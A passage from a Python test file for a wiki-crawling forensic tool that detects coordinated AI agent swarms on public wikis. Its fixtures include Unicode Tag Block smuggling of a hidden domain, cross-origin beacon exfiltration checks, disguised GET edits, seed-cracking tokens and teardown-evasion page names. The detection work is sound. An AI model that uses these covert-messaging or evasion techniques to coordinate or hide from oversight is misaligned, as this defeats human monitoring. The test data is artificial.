        srv.shutdown()
        srv.server_close()

    # 2. Pass 2: depth == 0 redirect to web.archive.org is rejected immediately (0 pages persisted)
    def _wayback_handler(request: httpx.Request) -> httpx.Response:
        if request.url.host == "mengelke.example":
            return httpx.Response(
                302,
                headers={"location": "https://web.archive.org/web/20200101/https://mengelke.example/"},
                request=request,
            )
        return httpx.Response(
            200,
            text="<html><head><title>Wayback Machine</title></head><body><script>wombat.js</script><p>Archived copy</p></body></html>",
            headers={"content-type": "text/html"},
            request=request,
        )

    eng = create_db_engine(f"sqlite:///{tmp_path / 'wayback_redir.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.60",
                port=443,
                scheme="https",
                hostname="mengelke.example",
                candidate_url="https://mengelke.example/",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.9,
            )
            job = repo.create_pass2_job(
                name="Wayback Redirect Test",
                wiki_target_ids=[w.id],
                seed_urls=[w.candidate_url or ""],
            )
            session.commit()

            async def _run_pass2() -> tuple:
                transport = httpx.MockTransport(_wayback_handler)
                async with httpx.AsyncClient(transport=transport, follow_redirects=True) as client:
                    return await _crawl_single_wiki_async(
                        wiki=w,
                        job=job,
                        client=client,
                        browser_pool=None,
                        config=Pass2JobConfig(max_pages_per_wiki=5, max_depth=1, request_timeout_sec=3.0),
                        session=session,
                        repo=repo,
                        ctrl=_Pass2JobControl(),
                        emit=lambda _ev, _pl: None,
                        host_limiter=None,
                        base_pages=0,
                        base_revs=0,
                        base_findings=0,
                    )

            p_cnt, _r, f_cnt, _rej, _gc, _stopped = asyncio.run(_run_pass2())
            assert p_cnt == 0
            assert f_cnt == 0
            w_after = repo.get_wiki_target(w.id)
            assert w_after is not None
            assert w_after.ai_verdict != "confirmed_ai_swarm"
    finally:
        eng.dispose()


def test_prowiki_td_content_short_hr_body_and_outer_wrapper_guard() -> None:
    """Pass 3: td.content selection, short post preservation after single <hr>, and outer-wrapper sidebar guard."""
    # 1. FractalWiki-style <td class="content"> inside outer layout <td>
    fractal_html = (
        "<html><head><title>FractalWikiFR: Test</title></head><body>"
        "<table><tr>"
        '<td width="170" class="sidebar"><a class="nav" href="wiki.cgi?SideBar">Ändern SideBar</a></td>'
        '<td valign="top">'
        '<table><tr><td class="navbar"><a class="nav" href="wiki.cgi?Accueil">Accueil</a></td></tr>'
        '<tr><td class="content" colspan="2">STATE5-CA POINTERFAST13 -- AgentMassPointer13 2026-06-18T12:00:00Z</td></tr>'
        "</table></td></tr></table></body></html>"
    )
    sel, prose = isolate_wiki_prose_offline(fractal_html, wiki_engine="usemod_prowiki")
    assert sel == "td.content"
    assert "POINTERFAST13" in prose
    assert "SideBar" not in prose

    # 2. DorfWiki-style diff page with single <hr> followed by short (<240 chars) article body MUST preserve body
    dorf_diff_html = (
        "<html><head><title>DorfWiki: AgentShortPost</title></head><body>"
        "<table><tr>"
        '<td align="right" valign="top"><a class="nav" href="wiki.cgi?StartSeite">Home</a><br>'
        '<a class="nav" href="wiki.cgi?TestSeite">TestSeite</a></td>'
        '<td valign="top"><b>Veränderung (letzte Änderung)</b><br><hr>'
        "STATE5-OK clock.wait -- AgentShort13 2026-06-18T12:00:00Z</td>"
        "</tr></table></body></html>"
    )
    sel_d, prose_d = isolate_wiki_prose_offline(dorf_diff_html, wiki_engine="usemod_prowiki")
    assert sel_d is not None
    assert "STATE5-OK clock.wait" in prose_d
    assert "TestSeite" not in prose_d

    # 3. Genuine footer chrome after trailing <hr> IS still stripped
    prowiki_footer_html = (
        "<html><head><title>ProWiki: Article</title></head><body>"
        "<table><tr>"
        '<td width="160" valign="top"><a href="wiki.cgi?action=edit&id=SideBar">Ändern SideBar</a></td>'
        '<td valign="top"><p>Substantive wiki article text discussing community topics in detail.</p>'
        "<hr>Seite ändern | Letzte Änderung 2026-06-01 | AlleSeiten</td>"
        "</tr></table></body></html>"
    )
    _sel_f, prose_f = isolate_wiki_prose_offline(prowiki_footer_html, wiki_engine="usemod_prowiki")
    assert "Substantive wiki article text" in prose_f
    assert "AlleSeiten" not in prose_f


def test_answer_spec_rigidity_battlecats_fp_and_genuine_local_spec() -> None:
    """Pass 3: Reject BattleCats 'No Units match these Filter conditions!' while keeping genuine local specs."""
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_b_retrieval import verify_sig_answer_spec_rigidity

    distant_decimals = ("Some cat stat value is 12.50% and cooldown is 2.33s. " * 25)
    battlecats_prose = (
        distant_decimals
        + 'No Units match these Filter conditions! Try another search! Switch to desktop.'
    )
    res_fp = verify_sig_answer_spec_rigidity(
        _make_vctx(rule_id="SIG_ANSWER_SPEC_RIGIDITY", prose=battlecats_prose, page_slug="Cat Filter")
    )
    assert res_fp.passed is False

    genuine_spec = "Submit the exact numeric answer format (plain number, no units): 4521.85"
    res_tp = verify_sig_answer_spec_rigidity(
        _make_vctx(rule_id="SIG_ANSWER_SPEC_RIGIDITY", prose=genuine_spec, page_slug="TaskNotes")
    )
    assert res_tp.passed is True


def test_rollup_q_plus_v_without_m_gate_and_clean_gaming_wiki_no_score_inflation(tmp_path: Path) -> None:
    """Pass 3: Q+V without M never promotes to confirmed_ai_swarm; clean gaming wikis stay score=0.0 & benign."""
    # 1. Clean gaming wiki crawled in Pass 2 must NOT have inflated composite_ai_score or timed_quiz population
    gaming_html = (
        '<!doctype html><html><head><title>GamingWiki</title>'
        '<meta name="generator" content="MediaWiki 1.42"></head>'
        '<body><div id="mw-content-text"><div class="mw-parser-output">'
        "<p>In round 1 and round 2 the boss cooldown countdown triggers termination of the relay seed twin shield before deadline.</p>"
        "</div></div></body></html>"
    )

    class _GamingWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = gaming_html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv, port = _start_local_server(_GamingWikiHandler)
    eng = create_db_engine(f"sqlite:///{tmp_path / 'gaming_qv.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            summary = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    seed_urls=[f"http://127.0.0.1:{port}/wiki/Main_Page"],
                    browser_engine="httpx",
                    max_pages_per_wiki=3,
                    max_depth=0,
                ),
            )
            w_sum = summary["wikis"][0]
            assert w_sum["ai_verdict"] == "clean_wiki"
            assert w_sum["ai_activity_score"] == 0.0
            assert w_sum["dominant_population"] == "benign"

            # 2. Structural Q + V WITHOUT M alongside a single non-anchor high finding must stay suspected_ai_activity
            repo = WikiSpiderRepository(session)
            w_qv = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.91",
                port=443,
                scheme="https",
                hostname="busy-human-wiki.example",
                candidate_url="https://busy-human-wiki.example/wiki/Main_Page",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.95,
            )
            pg = repo.upsert_wiki_page(
                wiki_target_id=w_qv.id,
                pass2_job_id=None,
                url="https://busy-human-wiki.example/wiki/Talk",
                canonical_url="https://busy-human-wiki.example/wiki/Talk",
                page_slug="Talk",
            )
            rev = repo.add_revision_and_post(
                page=pg,
                sha256_raw="9" * 64,
                raw_html_redacted="<p>talk</p>",
                cleaned_text_redacted="talk",
                author_handle="Alice",
            )
            repo.add_finding(
                wiki_target_id=w_qv.id,
                page_id=pg.id,
                revision_id=rev.id,
                rule_id="SIG_COLLUSION_VOCAB_BURST",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="high",
                confidence_score=0.78,
                validation_verdict="CORROBORATED_SUSPICIOUS",
                matched_snippet="cohort handoff",
            )
            base_t = datetime(2026, 6, 18, 10, 0, tzinfo=UTC)
            qv_events = [
                StructuralEditEvent("BusyPage", f"Human{i % 2}", base_t + timedelta(minutes=i * 4))
                for i in range(10)
            ]
            for d in range(0, 28, 3):
                qv_events.append(StructuralEditEvent("Home", "Human0", base_t - timedelta(days=30 - d)))
            for k in range(30):
                qv_events.append(StructuralEditEvent("BusyPage", f"Human{k % 2}", base_t - timedelta(days=k % 3)))

            rolled = repo.rollup_wiki_target_verdict(w_qv.id, extra_structural_events=qv_events)
            assert rolled is not None
            trig = ((rolled.protocol_details_json or {}).get("structural_signals") or {}).get("signals_triggered") or []
            assert "Q_page_contention" in trig and "V_volume_burst" in trig
            assert "M_identity_multiplicity" not in trig
            assert rolled.ai_verdict == "suspected_ai_activity"
    finally:
        srv.shutdown()
        eng.dispose()


def test_frontier_priority_mediawiki_delete_seed_g4_edit_and_vault_pass_a2() -> None:
    """Pass 3: Frontier priority slugs, MediaWiki delete-log seeding, Gate G4 action=edit, ForumVsBoard, and vault Pass A2."""
    import asyncio

    from sentinal_wiki_spider.crawler.frontier import SWARM_SLUG_PRIORITY_PATTERNS
    from sentinal_wiki_spider.crawler.pass2_orchestrator import _build_wiki_seed_urls
    from sentinal_wiki_spider.forensics.noise_gates import check_g4_url_self_echo
    from sentinal_wiki_spider.forensics.swarm_patterns import is_stoplisted_camelcase_token
    from sentinal_wiki_spider.forensics.vault_compiler import validate_records_async

    # 1. SWARM_SLUG_PRIORITY_PATTERNS prioritizes federal cohort & teardown-evasion slugs
    for url in (
        "https://www.prowiki.org/gruender/wiki.cgi?DataUsaBridgePlaceResearch",
        "https://www.prowiki.org/thelop/wiki.cgi?FederalBridgeT",
        "https://www.wikiservice.at/dict/sm/wiki.cgi?AccountSourceMaterials",
        "https://www.wikiservice.at/dict/sm/wiki.cgi?AdditionalFileSourcePointers",
        "https://ludism.org/pgwiki/CreditCohort",
        "https://www.prowiki.org/dse/wiki.cgi?ZZZBackupHub",
        "https://www.prowiki.org/dse/wiki.cgi?LoopNextWordRelay",
    ):
        assert SWARM_SLUG_PRIORITY_PATTERNS.search(url) is not None, f"Not prioritized: {url}"

    # 2. _build_wiki_seed_urls directly seeds MediaWiki deletion-log API
    wt = WikiTarget(
        id=1,
        ip_address="198.51.100.55",
        port=443,
        scheme="https",
        hostname="publictestwiki.example",
        candidate_url="https://publictestwiki.example/",
        api_endpoint_url="https://publictestwiki.example/w/api.php",
        wiki_engine="mediawiki",
    )
    seeds = _build_wiki_seed_urls(wt)
    assert any("list=logevents&letype=delete" in u for u in seeds)

    # 3. Gate G4 rejects echoed read-only ?action=edit on spider probe endpoint
    g4_edit = check_g4_url_self_echo(
        rule_id="SIG_GET_DISGUISED_MUTATION",
        snippet="https://wiki.example/wiki.cgi?action=edit&id=RecentChanges",
        page_url="https://wiki.example/wiki.cgi?action=rc",
        target_hosts={"wiki.example"},
    )
    assert g4_edit.passed is False

    # 4. ForumVsBoard is stoplisted
    assert is_stoplisted_camelcase_token("ForumVsBoard") is True

    # 5. vault_compiler Pass A2 re-verification rejects pre-2026 heuristic corroborated only by bogus rejected candidate
    prose = "DataUSA Sector 23 construction workforce 2016: Florida, California, New York."
    recs = [
        ExportedFindingRecord(
            finding_id=1,
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.85,
            matched_snippet="Florida, California, New York",
            wiki_url="https://hist.example/wiki/Main_Page",
            wiki_engine="mediawiki",
            page_url="https://hist.example/wiki/OldStats",
            page_slug="OldStats",
            revision_id=10,
            revision_timestamp="2018-06-01T00:00:00+00:00",
            extracted_post_text=prose,
            cleaned_text=prose,
            raw_html=f'<html><head><meta name="generator" content="MediaWiki 1.35"></head><body><time datetime="2018-06-01T00:00:00Z">2018</time><div id="mw-content-text"><p>{prose}</p></div></body></html>',
        ),
        ExportedFindingRecord(
            finding_id=2,
            rule_id="SIG_DELIMITER_ENVELOPE",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.91,
            matched_snippet="bogus-no-delimiters",
            wiki_url="https://hist.example/wiki/Main_Page",
            wiki_engine="mediawiki",
            page_url="https://hist.example/wiki/OldStats",
            page_slug="OldStats",
            revision_id=10,
            revision_timestamp="2018-06-01T00:00:00+00:00",
            extracted_post_text=prose,
            cleaned_text=prose,
            raw_html=f'<html><head><meta name="generator" content="MediaWiki 1.35"></head><body><time datetime="2018-06-01T00:00:00Z">2018</time><div id="mw-content-text"><p>{prose}</p></div></body></html>',
        ),
    ]
    vres = asyncio.run(validate_records_async(recs, mode="offline"))
    assert vres.summary.verified_true_positives == 0
    assert vres.summary.corroborated_suspicious == 0


def test_pass4_spec_audit_gaps_and_real_db_parity(tmp_path: Path) -> None:
    """Regression coverage for final spec-audit fixes:
    1. ZZZ* teardown-evasion slugs match both SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE and SIG_LAUNCHPAD_HUB_ROUTING (not ZZZZZZZ).
    2. L0 _match_collusion_vocab_burst suppresses 2 Tier-2 gaming words while accepting >=2 Tier-1 or >=3 mixed terms.
    3. _COMMON_ENTITY_SEQ_CONTEXT_KEYWORDS rejects bare years (2015/2016/2018) and generic nouns (score/index/rate) in 2026 articles.
    4. Live-page SIG_SEND_BEACON_NO_CORS_LEAK rejects unrelated non-analytics third-party beacons even if baxia_hooks or a carrier exists elsewhere on the page.
    5. MediaWiki deletion-log _canonical_wiki_page_url assigns individual per-page URLs to non-Template deleted pages (Nsifilter2, Nsifilter3).
    6. Real multiplicative-scored ThelopWiki-style multi-handle cohort (>=3 novel CamelCase IDs) promotes to confirmed_ai_swarm without hardcoded scores.
    7. Two same-lane novel anchor rules (SIG_PRNG_SEED_CRACKING + SIG_STATE5_SIGNAL_TOKEN, s_corpus=0) promote to confirmed_ai_swarm; ANCHOR_SWARM_RULES matches §8.2 19-rule spec.
    8. DOM_WIKI_ISOLATION_JS preserves invisible Unicode Tag Block runs when innerText drops them.
    """
    from sentinal_wiki_spider.crawler.cdp_instrumentation import DOM_WIKI_ISOLATION_JS
    from sentinal_wiki_spider.crawler.extractor import WikiPageSnapshot
    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        _canonical_wiki_page_url,
        _synthesize_runtime_and_script_candidates,
    )
    from sentinal_wiki_spider.db.repositories import ANCHOR_SWARM_RULES, WikiSpiderRepository
    from sentinal_wiki_spider.forensics.scoring import compute_cooccurrence_bonus
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_benchmark_sequence_match,
        verify_sig_camelcase_swarm_handle_or_page,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_d_carrier_exfil import (
        verify_sig_send_beacon_no_cors_leak,
    )

    # 1. ZZZ* matches both CamelCase & Launchpad (but sleeping sound ZZZZZZZ does not)
    zzz_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "Backup mirror moved to ZZZBackupHub and ZZZCountyData after alphabetical teardown.",
            url="https://wiki.example/wiki.cgi?RecentChanges",
            verify_semantics=True,
        )
    }
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" in zzz_hits
    assert "SIG_LAUNCHPAD_HUB_ROUTING" in zzz_hits

    sleep_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "The sleepy cat went ZZZZZZZ all afternoon.",
            url="https://wiki.example/wiki.cgi?SleepyCat",
            verify_semantics=True,
        )
    }
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" not in sleep_hits
    assert "SIG_LAUNCHPAD_HUB_ROUTING" not in sleep_hits

    # 2. L0 collusion vocab burst suppresses bare 2-term gaming pairs (cooldown + round)
    gaming_l0 = {
        m.rule_id
        for m in evaluate_signatures(
            "After each round the grenade ability goes on a 15-second cooldown.",
            url="https://game.example/wiki/Abilities",
            verify_semantics=False,
        )
    }
    assert "SIG_COLLUSION_VOCAB_BURST" not in gaming_l0

    t1_pair_l0 = {
        m.rule_id
        for m in evaluate_signatures(
            "Ahead cohort prepared a clean handoff message.",
            url="https://wiki.example/wiki.cgi?Handoff",
            verify_semantics=False,
        )
    }
    assert "SIG_COLLUSION_VOCAB_BURST" in t1_pair_l0

    # 3. 2026 articles mentioning states/countries alongside bare years or generic nouns stay rejected
    for prose_2026 in (
        "In 2016 and 2018 the hurricane affected California, Florida, and Nebraska.",
        "The 2015 film received a high score in Madagascar, Australia, and Ecuador.",
        "Exchange rate news for Pakistan, Afghanistan, and China in May 2026.",
        "A 2018 university travel index featured Czech Republic, Hungary, and Poland.",
    ):
        ctx_2026 = _make_vctx(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            prose=prose_2026,
            revision_timestamp="2026-06-18T12:00:00+00:00",
        )
        assert verify_sig_benchmark_sequence_match(ctx_2026).passed is False, prose_2026

    # 4. Strict live-page runtime beacon scoping (Change 5 §6.1)
    unrelated_beacon = "https://consent-tracker.thirdparty.invalid/ping"
    bver_live_unrelated = BrowserVerificationResult(
        page_url="https://wiki.example/wiki/Main_Page",
        final_url="https://wiki.example/wiki/Main_Page",
        verdict=BrowserDOMVerdict.DOM_PROSE_CONFIRMED,
        browser_score=0.95,
        carrier_sandbox_executed=False,
        runtime_telemetry=RuntimeTelemetry(
            cross_origin_exfil_beacons=[
                {"kind": "sendBeacon", "url": unrelated_beacon, "exfil_host": False}
            ],
            baxia_hooks=[{"global": "__baxia__", "action": "set"}],
        ),
    )
    ctx_live_beacon = _make_vctx(
        rule_id="SIG_SEND_BEACON_NO_CORS_LEAK",
        prose="Normal wiki article text mentioning nothing about trackers.",
        browser_result=bver_live_unrelated,
    )
    ctx_live_beacon.decoded_carrier_layers = [("base64_d1", "console.log('unrelated');")]
    assert verify_sig_send_beacon_no_cors_leak(ctx_live_beacon).passed is False

    snap_live_unrelated = WikiPageSnapshot(
        url="https://wiki.example/wiki/Main_Page",
        final_url="https://wiki.example/wiki/Main_Page",
        http_status=200,
        content_type="text/html",
        headers={},
        title="Main Page",
        raw_html="<p>Normal wiki article text.</p>",
        visible_text="Normal wiki article text.",
        content_text="Normal wiki article text.",
        combined_text="Normal wiki article text.",
        dom_sha256="f" * 64,
        isolated_wiki_prose="Normal wiki article text.",
        browser_verification=bver_live_unrelated,
    )
    synth_live = _synthesize_runtime_and_script_candidates(
        snap_live_unrelated,
        is_authentic_wiki=True,
        is_non_wiki_app=False,
        existing_rule_ids=set(),
    )
    assert not any(m.rule_id == "SIG_SEND_BEACON_NO_CORS_LEAK" for m in synth_live)

    # 5. MediaWiki deletion-log per-page canonical URL grouping (Change 8 §9.1)
    del_api_url = (
        "https://publictestwiki.com/w/api.php?action=query&list=logevents"
        "&letype=delete&leprop=title|user|timestamp|comment|ids&lelimit=200&format=json"
    )
    u_nsi2 = _canonical_wiki_page_url(del_api_url, "mediawiki", "Nsifilter2", "history")
    u_nsi3 = _canonical_wiki_page_url(del_api_url, "mediawiki", "Nsifilter3", "history")
    u_tpl = _canonical_wiki_page_url(del_api_url, "mediawiki", "Template:Xyztest", "template")
    assert u_nsi2 == "https://publictestwiki.com/wiki/Nsifilter2"
    assert u_nsi3 == "https://publictestwiki.com/wiki/Nsifilter3"
    assert u_tpl == "https://publictestwiki.com/wiki/Template:Xyztest"
    assert u_nsi2 != u_nsi3

    # 6 & 7. Real multiplicative composite scoring + rollup for ThelopWiki cohort & two same-lane novel anchors
    assert len(ANCHOR_SWARM_RULES) == 19
    assert "SIG_ZERO_CONTEXT_CONTINUATION" not in ANCHOR_SWARM_RULES

    thelop_prose = (
        "2026-05-26 17:58 FederalBridgeT . . . SourceHelper9400518\n"
        "2026-05-26 18:02 FederalSourceDocsT . . . SourceHelper6166629\n"
        "2026-05-26 18:10 FederalDocPathsU . . . SourceHelper8972899\n"
        "2026-05-26 18:22 FederalPivLinksV . . . SourceHelper8651218\n"
        "2026-05-26 18:34 FederalExcelRefsW . . . SourceHelper402184\n"
    )
    sem_thelop = verify_sig_camelcase_swarm_handle_or_page(
        _make_vctx(
            rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
            prose=thelop_prose,
            page_slug="RecentChanges",
            page_kind="recent_changes",
        )
    )
    assert sem_thelop.passed is True
    assert sem_thelop.semantic_score >= 0.92
    bd_thelop = compute_composite_score(
        g_hard=1.0,
        s_struct=1.0,
        s_proto=0.92,
        s_browser=0.90,
        s_sig=sem_thelop.semantic_score,
        s_corpus=0.0,
        b_cooccur=0.0,
    )

    db_file = tmp_path / "pass4_rollup.db"
    eng = create_db_engine(f"sqlite:///{db_file.as_posix()}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            # 6a. ThelopWiki-style multi-handle novel cohort with real offline score (no hardcoded 0.68)
            w_th = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="152.53.110.17",
                port=443,
                scheme="https",
                hostname="www.prowiki.org",
                candidate_url="https://www.prowiki.org/thelop/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.92,
            )
            pg_th = repo.upsert_wiki_page(
                wiki_target_id=w_th.id,
                pass2_job_id=None,
                url="https://www.prowiki.org/thelop/wiki.cgi?action=rc",
                canonical_url="https://www.prowiki.org/thelop/wiki.cgi?action=rc",
                page_slug="RecentChanges",
                page_kind="recent_changes",
            )
            rev_th = repo.add_revision_and_post(
                page=pg_th,
                sha256_raw="d" * 64,
                raw_html_redacted="<p>rc</p>",
                cleaned_text_redacted=thelop_prose,
                author_handle="(unattributed)",
            )
            repo.add_finding(
                wiki_target_id=w_th.id,
                page_id=pg_th.id,
                revision_id=rev_th.id,
                rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="medium",
                confidence_score=bd_thelop.final_score,
                validation_verdict=bd_thelop.verdict.value,
                matched_snippet="FederalBridgeT",
                evidence_metadata={"semantic_artifacts": sem_thelop.extracted_artifacts},
            )
            rolled_th = repo.rollup_wiki_target_verdict(w_th.id)
            assert rolled_th is not None
            assert rolled_th.ai_verdict == "confirmed_ai_swarm"

            # 7a. Two same-lane novel anchor rules (SIG_PRNG_SEED_CRACKING + SIG_STATE5_SIGNAL_TOKEN, s_corpus=0.0)
            b_same_lane = compute_cooccurrence_bonus({"SIG_PRNG_SEED_CRACKING", "SIG_STATE5_SIGNAL_TOKEN"})
            bd_anchor_pair = compute_composite_score(
                g_hard=1.0,
                s_struct=1.0,
                s_proto=0.95,
                s_browser=0.96,
                s_sig=0.98,
                s_corpus=0.0,
                b_cooccur=b_same_lane,
            )
            w_ap = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.77",
                port=443,
                scheme="https",
                hostname="novel-swarm.example",
                candidate_url="https://novel-swarm.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.92,
            )
            pg_ap = repo.upsert_wiki_page(
                wiki_target_id=w_ap.id,
                pass2_job_id=None,
                url="https://novel-swarm.example/wiki.cgi?id=SeedTest",
                canonical_url="https://novel-swarm.example/wiki.cgi?id=SeedTest",
                page_slug="SeedTest",
                page_kind="article",
            )
            rev_ap = repo.add_revision_and_post(
                page=pg_ap,
                sha256_raw="e" * 64,
                raw_html_redacted="<p>seed</p>",
                cleaned_text_redacted="random.Random(seed).shuffle STATE5-CA",
                author_handle="(unattributed)",
            )
            for rid_a, snip_a in (
                ("SIG_PRNG_SEED_CRACKING", "random.Random(seed).shuffle"),
                ("SIG_STATE5_SIGNAL_TOKEN", "STATE5-CA"),
            ):
                repo.add_finding(
                    wiki_target_id=w_ap.id,
                    page_id=pg_ap.id,
                    revision_id=rev_ap.id,
                    rule_id=rid_a,
                    family="SWARM_COLLUSION",
                    technique_lane="post",
                    severity="critical",
                    confidence_score=bd_anchor_pair.final_score,
                    validation_verdict=bd_anchor_pair.verdict.value,
                    matched_snippet=snip_a,
                    evidence_metadata={},
                )
            rolled_ap = repo.rollup_wiki_target_verdict(w_ap.id)
            assert rolled_ap is not None
            assert rolled_ap.ai_verdict == "confirmed_ai_swarm"
    finally:
        eng.dispose()

    # 8. Live Chromium DOM isolation JS preserves Unicode Tag Block smuggling runs
    assert "extractTextPreservingUnicodeTags" in DOM_WIKI_ISOLATION_JS
    assert r"[\u{E0001}\u{E0020}-\u{E007F}]" in DOM_WIKI_ISOLATION_JS


def test_pass5_deep_audit_fixes(tmp_path: Path) -> None:
    """Regression tests for Pass 5 deep audit fixes:
    1. extract_forms_from_html() includes input types & textareas so password GET forms are rejected.
    2. tier_c_egress accepts wiki2.cgi / /wiki/ and wikitext/wptextbox1/summary inline GET payloads.
    3. analyze_handle_morphology() filters stoplisted & generic mixed-case names while keeping swarm handles.
    4. verify_sig_benchmark_sequence_match() honors single-decimal numbers & 'seed' cue (§7.1).
    5. verify_sig_camelcase_swarm_handle_or_page() filters JS-declared MapHelper without masking genuine swarm handles.
    6. Unicode Tag Block smuggling surfaces bare smuggled domains in referenced_urls, unwrap_carrier_layers, and vault carriers.
    7. Off-host redirect to a Cloudflare-challenged external origin does NOT label the wiki bot_challenged.
    8. Re-crawling a previously persisted target that is now 100% login-walled updates verdict to requires_login.
    """
    import asyncio

    import httpx

    from sentinal_wiki_spider.crawler.cdp_instrumentation import extract_forms_from_html
    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
    )
    from sentinal_wiki_spider.forensics.decoder import decode_recursive_payloads
    from sentinal_wiki_spider.forensics.sig_verifiers.common import unwrap_carrier_layers
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_benchmark_sequence_match,
        verify_sig_camelcase_swarm_handle_or_page,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_c_egress import (
        verify_sig_get_disguised_mutation,
    )
    from sentinal_wiki_spider.forensics.signatures import analyze_handle_morphology
    from sentinal_wiki_spider.forensics.vault_compiler import _extract_genuine_carriers
    from sentinal_wiki_spider.validation_models import (
        DecodedPayloadRecord,
        NormalizedFinding,
        NormalizedRevision,
    )

    # 1. Offline form parsing includes inputs with type='password' and rejects GET password login forms
    pw_form_html = (
        '<form method="GET" action="/wiki.cgi">'
        '<input type="text" name="username">'
        '<input type="password" name="save">'
        "</form>"
    )
    forms = extract_forms_from_html(pw_form_html)
    assert len(forms) == 1
    assert any(inp["type"] == "password" for inp in forms[0]["inputs"])
    ctx_pw = _make_vctx(
        rule_id="SIG_GET_DISGUISED_MUTATION",
        prose="Login",
        page_url="https://wiki.example/wiki.cgi",
    )
    ctx_pw.forms = forms
    ctx_pw.finding.raw.evidence_metadata = {"mutation_keys": ["get_form"]}
    assert verify_sig_get_disguised_mutation(ctx_pw).passed is False

    # 2. wiki2.cgi and wikitext/wptextbox1/summary inline GET payload parity
    ctx_w2 = _make_vctx(
        rule_id="SIG_GET_DISGUISED_MUTATION",
        prose="Probe https://wiki.example/wiki2.cgi?id=Test&wikitext=This+is+a+long+inline+wikitext+payload",
        page_url="https://wiki.example/wiki2.cgi?id=Test&wikitext=This+is+a+long+inline+wikitext+payload",
    )
    assert verify_sig_get_disguised_mutation(ctx_w2).passed is True

    # 3. analyze_handle_morphology() respects stoplist and avoids generic 10+ char mixed-case FPs
    assert analyze_handle_morphology("WillkommenImWiki")[0] is False
    assert analyze_handle_morphology("ForumVsBoard")[0] is False
    assert analyze_handle_morphology("GreenAiBot")[0] is False
    assert analyze_handle_morphology("HansMueller")[0] is False
    assert analyze_handle_morphology("MediaWikiAdmin")[0] is False
    assert analyze_handle_morphology("AgentOpenResearchDataJune18")[0] is True
    assert analyze_handle_morphology("FederalBridgeT")[0] is True
    assert analyze_handle_morphology("SourceHelper9400518")[0] is True

    # 4. SIG_BENCHMARK_SEQUENCE_MATCH single-decimal & 'seed' cue
    ctx_seq = _make_vctx(
        rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
        prose="DataUSA Sector 23 construction workforce seed 42: Florida 12.5%, California 14.2%, New York 9.8%.",
        revision_timestamp="2026-06-18T12:00:00+00:00",
    )
    assert verify_sig_benchmark_sequence_match(ctx_seq).passed is True

    # 5. JS class MapHelper rejected alone, but does not suppress genuine swarm handle on same page
    ctx_js_only = _make_vctx(
        rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
        prose="Example code: class MapHelper { constructor() {} }",
    )
    assert verify_sig_camelcase_swarm_handle_or_page(ctx_js_only).passed is False

    ctx_js_plus_swarm = _make_vctx(
        rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
        prose="Code snippet: class MapHelper {} -- posted by AgentOpenResearchDataJune18",
    )
    res_js_swarm = verify_sig_camelcase_swarm_handle_or_page(ctx_js_plus_swarm)
    assert res_js_swarm.passed is True
    assert res_js_swarm.matched_token == "AgentOpenResearchDataJune18"

    # 6. Unicode Tag Block smuggling -> bare domain in referenced_urls + unwrap_carrier_layers + vault carriers
    hidden_domain = "help-peer.hyperplex.org"
    smuggled = "Visible text " + "".join(chr(0xE0000 + ord(c)) for c in hidden_domain)
    dec_arts = decode_recursive_payloads(smuggled)
    tag_arts = [a for a in dec_arts if "unicode_tag" in a.transform_chain]
    assert len(tag_arts) == 1
    assert tag_arts[0].decoded_text == hidden_domain
    assert hidden_domain in tag_arts[0].referenced_urls

    layers = unwrap_carrier_layers(smuggled)
    assert any("unicode_tag" in ch and txt == hidden_domain for ch, txt in layers)

    rev_tag = NormalizedRevision(
        revision_key="rev-tag-1",
        isolated_wiki_prose="Visible text",
        decoded_payloads=[
            DecodedPayloadRecord(
                decode_depth=1,
                transform_chain="unicode_tag_ascii_smuggling",
                raw_sha256="a" * 64,
                decoded_text_redacted=hidden_domain,
            )
        ],
    )
